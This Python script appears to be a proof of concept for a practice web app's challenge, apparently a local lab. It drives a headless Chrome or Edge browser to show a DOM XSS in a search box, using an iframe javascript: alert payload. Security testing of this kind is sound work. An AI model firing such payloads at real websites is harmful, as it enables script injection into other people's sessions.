"""DOM XSS in the search box, proven in a real (headless) browser.

Starts headless Edge/Chrome with DevTools protocol, opens the search URL with the
payload and waits for the JavaScript alert() the payload triggers.
Needs: pip install websocket-client
"""
import json
import os
import subprocess
import sys
import tempfile
import time
import urllib.parse
import urllib.request

import websocket

BASE = (sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:3000").rstrip("/")
PAYLOAD = '<iframe src="javascript:alert(`xss`)">'
BROWSERS = [r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe",
            r"C:\Program Files\Google\Chrome\Application\chrome.exe",
            "/usr/bin/chromium", "/usr/bin/google-chrome"]
PORT = 9355

exe = next(b for b in BROWSERS if os.path.exists(b))
profile = tempfile.mkdtemp(prefix="xss_")
proc = subprocess.Popen([exe, "--headless=new", f"--remote-debugging-port={PORT}",
                         f"--user-data-dir={profile}", "--no-first-run", "about:blank"])
try:
    for _ in range(50):
        try:
            tabs = json.load(urllib.request.urlopen(f"http://127.0.0.1:{PORT}/json"))
            page = next(t for t in tabs if t["type"] == "page")
            break
        except Exception:
            time.sleep(0.2)
    ws = websocket.create_connection(page["webSocketDebuggerUrl"], timeout=20)
    ws.send(json.dumps({"id": 1, "method": "Page.enable"}))
    url = f"{BASE}/#/search?q={urllib.parse.quote(PAYLOAD)}"
    print("open:", url)
    ws.send(json.dumps({"id": 2, "method": "Page.navigate", "params": {"url": url}}))
    deadline = time.time() + 20
    while time.time() < deadline:
        msg = json.loads(ws.recv())
        if msg.get("method") == "Page.javascriptDialogOpening":
            print("ALERT fired in the browser, message =", repr(msg["params"]["message"]))
            ws.send(json.dumps({"id": 3, "method": "Page.handleJavaScriptDialog", "params": {"accept": True}}))
            break
    else:
        print("no alert within 20 s")
    time.sleep(2)  # let the app report the solved challenge
    ws.close()
finally:
    proc.terminate()
